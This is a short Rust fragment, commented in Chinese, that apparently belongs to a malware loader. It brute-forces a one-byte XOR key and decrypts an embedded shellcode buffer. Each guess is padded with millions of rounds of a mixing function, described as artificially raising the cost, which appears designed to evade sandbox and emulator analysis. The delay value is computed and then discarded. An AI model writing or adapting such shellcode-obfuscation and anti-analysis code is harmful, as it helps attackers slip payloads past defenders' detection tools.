#[inline(never)]
pub fn slow_mix(mut x: u32) -> u32 {
    for _ in 0..8_000_000 {
        x ^= x.rotate_left(7);
        x = x.wrapping_mul(0x9E3779B1);
        x ^= x >> 11;
    }
    x
}

pub fn brute_force_decryption(
    hint_byte: u8,
    protected_sc: &[u8],
    key_size: usize,
    real_sc: &mut [u8],
) -> u8 {
    let mut b: u8 = 0;
    // 暴力破解b（最多256次）
    while {
    // 人为放大成本：每个 b 都要“付钱”
    let mut v = b as u32;
    for _ in 0..3 {
        v = slow_mix(v);
    }

    (protected_sc[0] ^ b) != hint_byte
} {
    b = b.wrapping_add(1);
}
    // 解密整个shellcode
    for i in 0..key_size {
        real_sc[i] = (protected_sc[i] ^ b).wrapping_sub(i as u8);
    }
    b
}